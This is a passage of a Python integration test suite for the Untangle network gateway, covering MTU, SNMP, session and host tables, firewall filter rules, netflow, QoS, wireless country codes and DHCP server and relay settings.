        # Most tests use asserts to stop the test on the first failure.
        # However, because we're trying to preserve the concept of a "default"
        # MTU value, we can't break out of the test.
        # Instead, run these tests in try/except and throw any exceptions
        # generared by an AssertException into a list of failure.
        # Then after success or failure, we can reset the MTU back and
        # assrt on the failure list being empty or not.
        failures = []
        try:
            # pppoe_failures = []
            for mtu in mtus:
                # Set MTU on devices
                print(f"\ntesting mtu={mtu}")
                for wan_index, device in enumerate(wan_physical_devices):
                    for i in range(len(netsettings['devices']['list'])):
                        if netsettings['devices']['list'][i]['deviceName'] == device:
                            netsettings['devices']['list'][i]['mtu'] = mtu
                            break

                global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

                for wan_index, device in enumerate(wan_physical_devices):
                    # Get the device MTU
                    ip_addr_results = subprocess.check_output(f"ip link show {physical_device}", shell=True)
                    re_value = re.search(r'mtu\s(\S+)', ip_addr_results.decode("utf-8"))
                    current_mtu_value = None
                    if re_value:
                        current_mtu_value = re_value.group(1)
                    print(f"current: {device} {current_mtu_value}")
                    if mtu is None or mtu == 0:
                        expected_mtu = default_mtu_values[wan_index]
                    else:
                        expected_mtu = mtu
                    print(f"mtu match: {device} {current_mtu_value}={expected_mtu}")
                    assert current_mtu_value == str(expected_mtu), f"{device}: current_mtu_value={current_mtu_value} == expected_mtu={expected_mtu}"

                    if device in wan_pppoe_devices:
                        pppoe_device = wan_pppoe_devices[device]
                        print(f"pppoe_device={pppoe_device}")
                        # On a bad MTU value, the PPPOE device won't come up
                        result = subprocess.call(f"ip link show | grep -q {pppoe_device}", shell=True)
                        assert result == 0, f"found pppoe_device={pppoe_device}"

                    if len(failures) > 0:
                        # No need to keep running if we have a failure
                        break
        except Exception as e:
            failures.append(e)

        # Reset back to defaults
        # Settins back to the "auto" value
        for i in range(len(netsettings['devices']['list'])):
            netsettings['devices']['list'][i]['mtu'] = 0

        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        # Manually set interface mtus back to original values
        for index, device in enumerate(wan_physical_devices):
            subprocess.check_output(f"ip link set {device} mtu {default_mtu_values[index]}", shell=True)

        assert len(failures) == 0, ", ".join(map(str, failures))

    # SNMP, v1/v2enabled, v3 disabled
    def test_130_snmp_v1v2_only(self):
        verify_snmp_walk()
        orig_system_settings = global_functions.uvmContext.systemManager().getSettings()
        system_settings = global_functions.uvmContext.systemManager().getSettings()
        system_settings['snmpSettings']['enabled'] = True
        system_settings['snmpSettings']['communityString'] = "atstest"
        system_settings['snmpSettings']['sysContact'] = "qa@untangle.com"
        system_settings['snmpSettings']['sendTraps'] = True
        system_settings['snmpSettings']['trapHost'] = remote_control.client_ip
        system_settings['snmpSettings']['port'] = 161
        system_settings['snmpSettings']['v3Enabled'] = False
        global_functions.uvmContext.systemManager().setSettings(system_settings)
        v2cResult = remote_control.run_command("snmpwalk -v 2c -c atstest " +  global_functions.get_lan_ip() + " | grep untangle")
        v3Result = remote_control.run_command("snmpwalk -v 3 -u testuser -l authPriv -a sha -A password -x des -X drowssap " +  global_functions.get_lan_ip() + " | grep untangle")
        global_functions.uvmContext.systemManager().setSettings(orig_system_settings)
        assert( v2cResult == 0 )
        assert( v3Result == 1 )

    def test_133_snmp_v3_sha_des(self):
        verify_snmp_walk()
        orig_system_settings = global_functions.uvmContext.systemManager().getSettings()
        system_settings = global_functions.uvmContext.systemManager().getSettings()
        system_settings['snmpSettings']['enabled'] = True
        system_settings['snmpSettings']['communityString'] = "atstest"
        system_settings['snmpSettings']['sysContact'] = "qa@untangle.com"
        system_settings['snmpSettings']['sendTraps'] = True
        system_settings['snmpSettings']['trapHost'] = remote_control.client_ip
        system_settings['snmpSettings']['port'] = 161
        commands = set_snmp_v3_settings( system_settings['snmpSettings'], True, "testuser", "sha", "shapassword", "des", "despassword", False )
        global_functions.uvmContext.systemManager().setSettings(system_settings)
        v2cResult = try_snmp_command( commands[0] )
        v3Result = try_snmp_command( commands[1] )
        global_functions.uvmContext.systemManager().setSettings(orig_system_settings)
        assert( v2cResult == 0 )
        assert( v3Result == 0 )

    def test_134_snmp_v3_sha_aes(self):
        verify_snmp_walk()
        orig_system_settings = global_functions.uvmContext.systemManager().getSettings()
        system_settings = global_functions.uvmContext.systemManager().getSettings()
        system_settings['snmpSettings']['enabled'] = True
        system_settings['snmpSettings']['communityString'] = "atstest"
        system_settings['snmpSettings']['sysContact'] = "qa@untangle.com"
        system_settings['snmpSettings']['sendTraps'] = True
        system_settings['snmpSettings']['trapHost'] = remote_control.client_ip
        system_settings['snmpSettings']['port'] = 161
        commands = set_snmp_v3_settings( system_settings['snmpSettings'], True, "testuser", "sha", "shapassword", "aes", "aespassword", False )
        global_functions.uvmContext.systemManager().setSettings(system_settings)
        v2cResult = try_snmp_command( commands[0] )
        v3Result = try_snmp_command( commands[1] )
        global_functions.uvmContext.systemManager().setSettings(orig_system_settings)
        assert( v2cResult == 0 )
        assert( v3Result == 0 )

    def test_135_snmp_v3_md5_des(self):
        verify_snmp_walk()
        orig_system_settings = global_functions.uvmContext.systemManager().getSettings()
        system_settings = global_functions.uvmContext.systemManager().getSettings()
        system_settings['snmpSettings']['enabled'] = True
        system_settings['snmpSettings']['communityString'] = "atstest"
        system_settings['snmpSettings']['sysContact'] = "qa@untangle.com"
        system_settings['snmpSettings']['sendTraps'] = True
        system_settings['snmpSettings']['trapHost'] = remote_control.client_ip
        system_settings['snmpSettings']['port'] = 161
        commands = set_snmp_v3_settings( system_settings['snmpSettings'], True, "testuser", "md5", "md5password", "des", "despassword", False )
        global_functions.uvmContext.systemManager().setSettings(system_settings)
        v2cResult = try_snmp_command( commands[0] )
        v3Result = try_snmp_command( commands[1] )
        global_functions.uvmContext.systemManager().setSettings(orig_system_settings)
        assert( v2cResult == 0 )
        assert( v3Result == 0 )

    def test_136_snmp_v3_md5_aes(self):
        verify_snmp_walk()
        orig_system_settings = global_functions.uvmContext.systemManager().getSettings()
        system_settings = global_functions.uvmContext.systemManager().getSettings()
        system_settings['snmpSettings']['enabled'] = True
        system_settings['snmpSettings']['communityString'] = "atstest"
        system_settings['snmpSettings']['sysContact'] = "qa@untangle.com"
        system_settings['snmpSettings']['sendTraps'] = True
        system_settings['snmpSettings']['trapHost'] = remote_control.client_ip
        system_settings['snmpSettings']['port'] = 161
        commands = set_snmp_v3_settings( system_settings['snmpSettings'], True, "testuser", "md5", "md5password", "aes", "aespassword", False )
        global_functions.uvmContext.systemManager().setSettings(system_settings)
        v2cResult = try_snmp_command( commands[0] )
        v3Result = try_snmp_command( commands[1] )
        global_functions.uvmContext.systemManager().setSettings(orig_system_settings)
        assert( v2cResult == 0 )
        assert( v3Result == 0 )

    def test_137_snmp_v3_required(self):
        verify_snmp_walk()
        orig_system_settings = global_functions.uvmContext.systemManager().getSettings()
        system_settings = global_functions.uvmContext.systemManager().getSettings()
        system_settings['snmpSettings']['enabled'] = True
        system_settings['snmpSettings']['communityString'] = "atstest"
        system_settings['snmpSettings']['sysContact'] = "qa@untangle.com"
        system_settings['snmpSettings']['sendTraps'] = True
        system_settings['snmpSettings']['trapHost'] = remote_control.client_ip
        system_settings['snmpSettings']['port'] = 161
        commands = set_snmp_v3_settings( system_settings['snmpSettings'], True, "testuser", "sha", "shapassword", "aes", "aespassword", True )
        global_functions.uvmContext.systemManager().setSettings(system_settings)
        v2cResult = try_snmp_command( commands[0] )
        v3Result = try_snmp_command( commands[1] )
        global_functions.uvmContext.systemManager().setSettings(orig_system_settings)
        assert( v2cResult == 1 )
        assert( v3Result == 0 )

    def test_138_snmp_disabled(self):
        verify_snmp_walk()
        orig_system_settings = global_functions.uvmContext.systemManager().getSettings()
        system_settings = global_functions.uvmContext.systemManager().getSettings()
        system_settings['snmpSettings']['enabled'] = False
        global_functions.uvmContext.systemManager().setSettings(system_settings)
        result = remote_control.run_command("snmpwalk -v 2c -c atstest " + global_functions.get_lan_ip() + " | grep untangle")
        global_functions.uvmContext.systemManager().setSettings(orig_system_settings)
        assert(result == 1)

    def test_140_sessions_table(self):
        found_test_session = False
        remote_control.run_command("nohup netcat -d -4 test.untangle.com 80 >/dev/null 2>&1",stdout=False,nowait=True)
        loopLimit = 5
        while ((not found_test_session) and (loopLimit > 0)):
            loopLimit -= 1
            time.sleep(1)
            result = global_functions.uvmContext.sessionMonitor().getMergedSessions()
            sessionList = result['list']
            # find session generated with netcat in session table.
            for i in range(len(sessionList)):
                # print(sessionList[i])
                # print("------------------------------")
                if (sessionList[i]['preNatClient'] == remote_control.client_ip) and \
                   (sessionList[i]['postNatServer'] == test_untangle_com_ip) and \
                   (sessionList[i]['postNatServerPort'] == 80) and \
                   (not sessionList[i]['bypassed']):
                    found_test_session = True
                    break
        remote_control.run_command("pkill netcat")
        assert(found_test_session)

    def test_141_hosts_table(self):
        found_test_session = False
        remote_control.run_command("nohup netcat -d -4 test.untangle.com 80 >/dev/null 2>&1",stdout=False,nowait=True)
        time.sleep(2) # since we launched netcat in background, give it a second to establish connection
        result = global_functions.uvmContext.hostTable().getHosts()
        hostList = result['list']
        # find session generated with netcat in session table.
        for i in range(len(hostList)):
            # print(hostList[i])
            # print("------------------------------")
            if (hostList[i]['address'] == remote_control.client_ip):
                foundHost = True
                break
        remote_control.run_command("pkill netcat")
        assert(foundHost)

    # Test logging of blocked sessions via untangle-nflogd
    @pytest.mark.slow
    def test_150_filter_rules_blocked_event_log(self):
        if runtests.quick_tests_only:
            raise unittest.SkipTest('Skipping a time consuming test')
        # verify port 80 is open
        result1 = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", uri="http://test.untangle.com"))

        # Add a block rule for port 80 and enabled blocked session logging
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        netsettings['filterRules']['list'] = [ create_filter_rules("DST_PORT","80","PROTOCOL","TCP",True) ]
        netsettings['logBlockedSessions'] = True
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        for i in range(0, 10):
            # make the request again which should now be blocked and logged
            result2 = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", uri="http://test.untangle.com/"))

            # grab all of the blocked events for checking later
            events = global_functions.get_events('Network','Blocked Sessions',None,100)
            found = global_functions.check_events( events.get('list'), 100,
                                                   "s_server_addr", test_untangle_com_ip,
                                                   "c_client_addr", remote_control.client_ip,
                                                   "local_addr", remote_control.client_ip,
                                                   "remote_addr", test_untangle_com_ip,
                                                   "s_server_port", 80)
            if found:
                break

            # give the NetFilterLogger time to receive and write the event
            # This is necessary because we have no way to "flush" events
            # Sleep 10 before trying again
            time.sleep(10)

        # put the network settings back the way we found them
        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)

        # make sure all of our tests were successful
        assert (result1 == 0)
        assert (result2 != 0)

        assert(events != None)
        assert(found)

    
    def test_148_invert_iptables_command(self):
        file_path = '/etc/untangle/iptables-rules.d/240-filter-rules'
          # Lines to search for in the file content
        expected_iptables_commands = [
            "${IPTABLES} -t filter -A filter-rules  -m mac ! --mac-source 08:00:27:96:11:ee  -m comment --comment \"Rule #1\"  -m iprange ! --src-range 192.168.56.150-192.168.56.155  -j NFLOG --nflog-prefix 'filter_blocked'",
            "${IPTABLES} -t filter -A filter-rules  -m mac ! --mac-source 08:00:27:96:11:ee  -m comment --comment \"Rule #1\"  -m iprange ! --src-range 192.168.56.150-192.168.56.155  -j REJECT",
            "${IP6TABLES} -t filter -A filter-rules  -m mac ! --mac-source 08:00:27:96:11:ee  -m comment --comment \"Rule #1\"  -m iprange ! --src-range 192.168.56.150-192.168.56.155  -j REJECT"
        ]
        
        # Add a block rule with invert operator for MacAddress and 
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        netsettings['filterRules']['list'] = [ create_invert_filter_rules("SRC_MAC","08:00:27:96:11:ee","SRC_ADDR","192.168.56.150-192.168.56.155",True) ]
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        # Open the file and check if the command is generated as expected
        with open(file_path, 'r') as file:
            file_contents = file.read()
            # Check if each line is present in the file content
            all_lines_found = all(expected_iptables_commands in file_contents for expected_iptables_commands in expected_iptables_commands)

        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)
        # Check if the expected command is equals to actual command
        if all_lines_found:
            self.assertTrue(True)  
        else:
            self.assertTrue(False)

    # Test that filter rule's SRC_ADDR condition supports commas
    def test_151_filter_rules_blocked_src_comma(self):
        # verify port 80 is open
        result1 = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", uri="http://test.untangle.com"))

        # Add a block rule for port 80 and enabled blocked session logging
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        netsettings['filterRules']['list'] = [ create_filter_rules("SRC_ADDR",remote_control.client_ip+",1.2.3.4","PROTOCOL","TCP",True) ]
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        # make the request again which should now be blocked
        result2 = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", uri="http://test.untangle.com/"))

        # put the network settings back the way we found them
        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)

        assert (result1 == 0)
        assert (result2 != 0)

    # Test that filter rule's SRC_ADDR condition supports commas and many many entries
    # This is because iptables only supports so many entries so the rules must be broken apart
    def test_152_filter_rules_blocked_src_comma_many(self):
        # verify port 80 is open
        result1 = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", uri="http://test.untangle.com"))

        str = ""
        for i in range(0,20):
            str += "1.2.3.4,"
        str += remote_control.client_ip

        # Add a block rule for port 80 and enabled blocked session logging
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        netsettings['filterRules']['list'] = [ create_filter_rules("SRC_ADDR",str,"PROTOCOL","TCP",True) ]
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        # make the request again which should now be blocked
        result2 = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", uri="http://test.untangle.com/"))

        # put the network settings back the way we found them
        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)

        assert (result1 == 0)
        assert (result2 != 0)

    # Test that filter rule's SRC_MAC condition supports commas
    def test_153_filter_rules_blocked_src_mac_comma(self):
        remote_control.run_command("nohup netcat -d -4 test.untangle.com 80 >/dev/null 2>&1",stdout=False,nowait=True)
        time.sleep(2) # since we launched netcat in background, give it a second to establish connection
        host_list = global_functions.uvmContext.hostTable().getHosts()['list']
        # find session generated with netcat in session table.
        for i in range(len(host_list)):
            # print(host_list[i])
            # print("------------------------------")
            if (host_list[i]['address'] == remote_control.client_ip):
                found_host = host_list[i]
                break
        remote_control.run_command("pkill netcat")
        assert(found_host != None)
        if found_host.get('macAddress') == None:
            raise unittest.SkipTest('Skipping because we dont know the MAC')
        
        print((found_host.get('macAddress')))
        # verify port 80 is open
        result1 = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", uri="http://test.untangle.com"))

        # Add a block rule for port 80 and enabled blocked session logging
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        netsettings['filterRules']['list'] = [ create_filter_rules("SRC_MAC",found_host.get('macAddress')+",22:22:22:22:22:22","PROTOCOL","TCP",True) ]
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        # make the request again which should now be blocked
        result2 = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", uri="http://test.untangle.com/"))

        # put the network settings back the way we found them
        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)

        assert (result1 == 0)
        assert (result2 != 0)

    # Test that filter rule's CLIENT_TAGGED condition supports commas
    def test_154_filter_rules_blocked_client_tagged(self):
        # verify port 80 is open
        result1 = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", uri="http://test.untangle.com"))

        global_functions.host_tags_add("foobar")
        
        # Add a block rule for port 80 and enabled blocked session logging
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        netsettings['filterRules']['list'] = [ create_filter_rules("CLIENT_TAGGED","foobar","PROTOCOL","TCP",True) ]
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        # make the request again which should now be blocked
        result2 = remote_control.run_command(global_functions.build_wget_command(output_file="/dev/null", uri="http://test.untangle.com/"))

        global_functions.host_tags_clear()
        
        # put the network settings back the way we found them
        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)

        assert (result1 == 0)
        assert (result2 != 0)
        
    # Test UDP traceroute
    def test_160_traceroute_udp(self):
        traceroute_exists = remote_control.run_command("test -x /usr/sbin/traceroute")
        if traceroute_exists != 0:
            raise unittest.SkipTest("Traceroute app needs to be installed on client")
        result = remote_control.run_command("/usr/sbin/traceroute test.untangle.com", stdout=True)
        # 3 occurances of ms per line so check for at least two lines of ms times.
        assert(result.count('ms') > 4) 

    def test_180_netflow_enable_disable(self):
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        netsettings['netflowSettings']['enabled'] = True
        netsettings['netflowSettings']['host'] = global_functions.LIST_SYSLOG_SERVER
        netsettings['netflowSettings']['port'] = 9555
        netsettings['netflowSettings']['version'] = "9"
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)
        # check if netflow is running
        result1 = subprocess.call("ps aux | grep softflowd | grep -v grep >/dev/null 2>&1", shell=True)

        # check if netflow stops running if disabled.
        netsettings['netflowSettings']['enabled'] = False
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)
        result2 = subprocess.call("ps aux | grep softflowd | grep -v grep >/dev/null 2>&1", shell=True)

        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)

        assert(result1 == 0)
        assert(result2 == 1)

    def test_190_qos_statistics(self):
        # Check of the QoS Statistics script is returning the proper string.        
        # Enable QoS if not enabled
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        netsettings['qosSettings']['qosEnabled'] = True
        i = 0
        for interface in netsettings['interfaces']['list']:
            if interface['isWan']:
                netsettings['interfaces']['list'][i]['downloadBandwidthKbps']=10000
                netsettings['interfaces']['list'][i]['uploadBandwidthKbps']=10000
            i += 1
        netsettings['bypassRules']['list'] = []
        netsettings['qosSettings']['qosRules']['list'] = []
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)
        
        found = False
        timeout = 60
        qos_data = []
        remote_control.is_online() # generate some traffic.
        while not found and timeout > 0:
            timeout -= 1
            time.sleep(1)
            qos_output_obj = subprocess.run("/usr/share/untangle/bin/qos-status.py", capture_output=True)
            if qos_output_obj.returncode != 0 or qos_output_obj.stdout is None :
                timeout -= 1
                time.sleep(1)
                continue
            qos_query_output = qos_output_obj.stdout
            qos_output_decode = qos_query_output.decode("utf-8")
            # The JSON returned is using single quotes which is not JSON spec RFC7159 
            qos_output_decode = qos_output_decode.replace("\'", "\"")
            qos_data = json.loads(qos_output_decode)
            if qos_data:
                found = True
            else:
                global_functions.get_download_speed()
        assert(qos_data[0]["priority"] != '')

    def test_201_wireless_current_country_code_channels(self):
        """
        Verify we can get channels for the current country code
        """
        wireless_interfaces_found = False
        wireless_system_dev = None
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        for interface in netsettings['interfaces']['list']:
            if interface['isWirelessInterface'] is True:
                wireless_interfaces_found = True
                wireless_system_dev = interface["systemDev"]
                break

        if wireless_interfaces_found is False:
            raise unittest.SkipTest("missing wireless interfaces")

        channels = global_functions.uvmContext.networkManager().getWirelessChannels(wireless_system_dev,"")
        assert(len(channels) > 0)

    def test_202_wireless_test_country_code_channels(self):
        """
        Verify we can get channels for the new target country code
        """
        wireless_interfaces_found = False
        wireless_system_dev = None
        original_wireless_country_code = None
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        for interface in netsettings['interfaces']['list']:
            if interface['isWirelessInterface'] is True:
                wireless_interfaces_found = True
                original_wireless_country_code = interface['wirelessCountryCode']
                interface['wirelessCountryCode'] = ""
                wireless_system_dev = interface["systemDev"]
                break

        if wireless_interfaces_found is False:
            raise unittest.SkipTest("missing wireless interfaces")

        if global_functions.uvmContext.networkManager().isWirelessRegulatoryCompliant(wireless_system_dev) is False:
            raise unittest.SkipTest("cannot change country code on non-compliant driver")

        # Get current channels
        original_channels = global_functions.uvmContext.networkManager().getWirelessChannels(wireless_system_dev,"")
        assert(len(original_channels) > 0)

        current_driver_regulatory_country_code = global_functions.uvmContext.networkManager().getWirelessRegulatoryCountryCode(wireless_system_dev)

        # Want a different regulatory country code to verify the country counts are not the same
        if original_wireless_country_code == "US" or current_driver_regulatory_country_code == "US":
            test_country_code = "JP"
        else:
            test_country_code = "US"
        test_channels = global_functions.uvmContext.networkManager().getWirelessChannels(wireless_system_dev,test_country_code)
        assert(len(test_channels) > 0)

        print(f"expecting: original_channels={len(original_channels)} != test_channels={len(test_channels)}")

        assert(len(test_channels) != len(original_channels))

    def test_203_wireless_valid_regulatory_country_codes(self):
        """
        Verify we have a non-zero list of regulatory country codes
        If our list is zero, we are likely missing a crda file like /usr/lib/crda/regulatory.bin.
        """
        wireless_interfaces_found = False
        wireless_system_dev = None
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        for interface in netsettings['interfaces']['list']:
            if interface['isWirelessInterface'] is True:
                wireless_interfaces_found = True
                wireless_system_dev = interface["systemDev"]
                break

        if wireless_interfaces_found is False:
            raise unittest.SkipTest("missing wireless interfaces")

        countries = global_functions.uvmContext.networkManager().getWirelessValidRegulatoryCountryCodes(wireless_system_dev)
        print(countries)
        assert(len(countries) > 0)

    def test_350_lan_dhcp_server(self):
        """
        Verify DHCP server on LAN interface
        """
        lan_interface = None
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        for interface in netsettings['interfaces']['list']:
            if interface.get("configType") != 'ADDRESSED':
                continue
            if interface.get("isWan"):
                continue
            lan_interface = interface
            break

        if lan_interface is None:
            raise unittest.SkipTest("missing LAN interface")

        lan_address = lan_interface["v4StaticAddress"]
        lan_subnet = lan_interface["v4StaticNetmask"]

        # Default DHCP settings
        lan_interface["dhcpType"] = "SERVER"
        dhcp_range_start = ".".join(lan_address.split(".")[0:3]) + ".98"
        dhcp_range_end = ".".join(lan_address.split(".")[0:3]) + ".99"
        lan_interface["dhcpRangeStart"] = dhcp_range_start
        lan_interface["dhcpRangeEnd"] = dhcp_range_end
        lan_interface["dhcpDnsOverride"] = ""
        lan_interface["dhcpGatewayOverride"] = ""
        lan_interface["dhcpNetmaskOverride"] = ""
        lan_interface["dhcpPrefixOverride"] = None
        lan_interface["dhcpOptions"]["list"] = []

        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        dhcp_results = global_functions.get_dhcp_client_results()
        if dhcp_results["no_privileges"]:
            raise unittest.SkipTest("client does not have privileges")

        print(dhcp_results)
        assert dhcp_results["dhcp"]["ip_offered"] == dhcp_range_start or dhcp_results["dhcp"]["ip_offered"] == dhcp_range_end, "offered IP address in range"
        assert dhcp_results["dhcp"]["subnet_mask"] == lan_subnet, "subnet mask"
        assert dhcp_results["dhcp"]["router"] == lan_address, "gateway address is lan address"
        assert dhcp_results["dhcp"]["domain_name_server"] == lan_address, "dns address is lan address"

    def test_351_lan_dhcp_server_override_and_options(self):
        """
        Verify DHCP server on LAN interface
        """
        lan_interface = None
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        for interface in netsettings['interfaces']['list']:
            if interface.get("configType") != 'ADDRESSED':
                continue
            if interface.get("isWan"):
                continue
            lan_interface = interface
            break

        if lan_interface is None:
            raise unittest.SkipTest("missing LAN interface")

        lan_address = lan_interface["v4StaticAddress"]
        lan_subnet = lan_interface["v4StaticNetmask"]

        # Override and some options
        lan_interface["dhcpType"] = "SERVER"
        dhcp_range_start = ".".join(lan_address.split(".")[0:3]) + ".98"
        dhcp_range_end = ".".join(lan_address.split(".")[0:3]) + ".99"
        lan_dns = ".".join(lan_address.split(".")[0:3]) + ".10"
        lan_gateway = ".".join(lan_address.split(".")[0:3]) + ".11"
        lan_prefix = 25
        lan_subnet = "255.255.255.128"
        time_server = "1.2.3.4"
        lan_interface["dhcpRangeStart"] = dhcp_range_start
        lan_interface["dhcpRangeEnd"] = dhcp_range_end
        lan_interface["dhcpDnsOverride"] = lan_dns
        lan_interface["dhcpGatewayOverride"] = lan_gateway
        lan_interface["dhcpNetmaskOverride"] = lan_subnet
        lan_interface["dhcpPrefixOverride"] = lan_prefix
        lan_interface["dhcpOptions"]["list"] = [{
            "description": "time server",
            "enabled": True,
            "javaClass": "com.untangle.uvm.network.DhcpOption",
            "value": f"4,{time_server}"
        }]

        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        dhcp_results = global_functions.get_dhcp_client_results()
        if dhcp_results["no_privileges"]:
            raise unittest.SkipTest("client does not have privileges")
        print(dhcp_results)

        assert dhcp_results["dhcp"]["ip_offered"] == dhcp_range_start or dhcp_results["dhcp"]["ip_offered"] == dhcp_range_end, "offered IP address in range"
        assert dhcp_results["dhcp"]["subnet_mask"] == lan_subnet, "subnet mask"
        assert dhcp_results["dhcp"]["router"] == lan_gateway, "gateway address overridden"
        assert dhcp_results["dhcp"]["domain_name_server"] == lan_dns, "dns address overridden"
        assert dhcp_results["dhcp"]["time_server"] == time_server, "option for time server"

        # Extended options
        multi_dns_addresses="1.2.3.4, 2.3.4.5, 3.4.5.6"
        vendor_specific_string="ConfigServers=10.0.63.10, country=1, language=1, layer2tagging=1, vlanid=13"
        lan_interface["dhcpOptions"]["list"] = [{
            "description": "multi DNS",
            "enabled": True,
            "javaClass": "com.untangle.uvm.network.DhcpOption",
            "value": f"6,{multi_dns_addresses}"
        },{
            "description": "non-quoted vendor specific information",
            "enabled": True,
            "javaClass": "com.untangle.uvm.network.DhcpOption",
            "value": f"43,{vendor_specific_string}"
        }]
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        dhcp_results = global_functions.get_dhcp_client_results()
        if dhcp_results["no_privileges"]:
            raise unittest.SkipTest("client does not have privileges")
        print(dhcp_results)

        assert dhcp_results["dhcp"]["domain_name_server"] == multi_dns_addresses, "multi dns address overridden"
        assert dhcp_results["dhcp"]["vendor_specific_information"] == vendor_specific_string, "vendor specific string"

        # Extended options - quoted string
        # String should come back as if it were not quoted
        lan_interface["dhcpOptions"]["list"] = [{
            "description": "quoted vendor specific information",
            "enabled": True,
            "javaClass": "com.untangle.uvm.network.DhcpOption",
            "value": f"43,\"{vendor_specific_string}\""
        }]
        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        dhcp_results = global_functions.get_dhcp_client_results()
        if dhcp_results["no_privileges"]:
            raise unittest.SkipTest("client does not have privileges")
        print(dhcp_results)

        assert dhcp_results["dhcp"]["vendor_specific_information"] == vendor_specific_string, "vendor specific string"

    def test_352_lan_dhcp_relay(self):
        """
        Verify DHCP dhcp on LAN interface
        """
        lan_interface = None
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        for interface in netsettings['interfaces']['list']:
            if interface.get("configType") != 'ADDRESSED':
                continue
            if interface.get("isWan"):
                continue
            lan_interface = interface
            break

        if lan_interface is None:
            raise unittest.SkipTest("missing LAN interface")

        # Establish ipsec tunnel to remote DHCP server
        try:
            app_ipsec = NetworkTests.get_app("ipsec-vpn")
        except:
            raise unittest.SkipTest("app %s already instantiated" % "ipsec-vpn")
        ipsec_app_settings = app_ipsec.getSettings()
        ipsec_app_settings["tunnels"]["list"].append(test_ipsec_vpn.build_ipsec_tunnel())
        app_ipsec.setSettings(ipsec_app_settings)

        ping_result = 1
        timeout = 10
        while (ping_result and timeout > 0):
            timeout -= 1
            time.sleep(1)
            ping_result = subprocess.call(["ping","-c","1",test_ipsec_vpn.IPSEC_HOST_LAN_IP],stdout=subprocess.PIPE,stderr=subprocess.PIPE)

        if ping_result:
            assert False, "unable to establish ipsec connection"

        # Default DHCP settings
        lan_interface["dhcpType"] = "RELAY"
        lan_interface["dhcpRelayAddress"] = DHCP_RELAY_ADDRESS

        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        dhcp_results = global_functions.get_dhcp_client_results()
        if dhcp_results["no_privileges"]:
            raise unittest.SkipTest("client does not have privileges")

        print(dhcp_results)

        # Not so easy to verify results, but being defined is enough
        assert "ip_offered" in dhcp_results["dhcp"], "offered IP address in range"
        assert "subnet_mask" in dhcp_results["dhcp"], "offered subnet mask"
        assert "router" in dhcp_results["dhcp"], "offered gateway"
        assert "domain_name_server" in dhcp_results["dhcp"], "offered DNS address"
        # Identifier tends to be firist IP address which is typically WAN but could be LAN depending on order, so try both
        assert dhcp_results["dhcp"]["server_identifier"] == DHCP_RELAY_ADDRESS or dhcp_results["dhcp"]["server_identifier"] == test_ipsec_vpn.IPSEC_HOST, "received from relay host"

    def test_353_lan_dhcp_disabled(self):
        """
        Verify DHCP server/relay disabled on LAN interface
        """
        lan_interface = None
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        for interface in netsettings['interfaces']['list']:
            if interface.get("configType") != 'ADDRESSED':
                continue
            if interface.get("isWan"):
                continue
            lan_interface = interface
            break

        if lan_interface is None:
            raise unittest.SkipTest("missing LAN interface")

        lan_interface["dhcpType"] = "DISABLED"

        global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)

        dhcp_results = global_functions.get_dhcp_client_results()
        if dhcp_results["no_privileges"]:
            raise unittest.SkipTest("client does not have privileges")

        print(dhcp_results)
        assert len(dhcp_results["dhcp"].keys()) == 0, "empty dhcp results"

    def test_360_dhcp_global_options_maximum_leases(self):
        """
        Verify changing DHCP max leases
        Do so by validating that the number we specify is written to the apprpriate dnsmasq configuration.
        """
        values = [5000, 100000, 10000000]
        netsettings = global_functions.uvmContext.networkManager().getNetworkSettings()
        for value in values:
            netsettings["dhcpMaxLeases"] = value
            global_functions.uvmContext.networkManager().setNetworkSettings(netsettings)
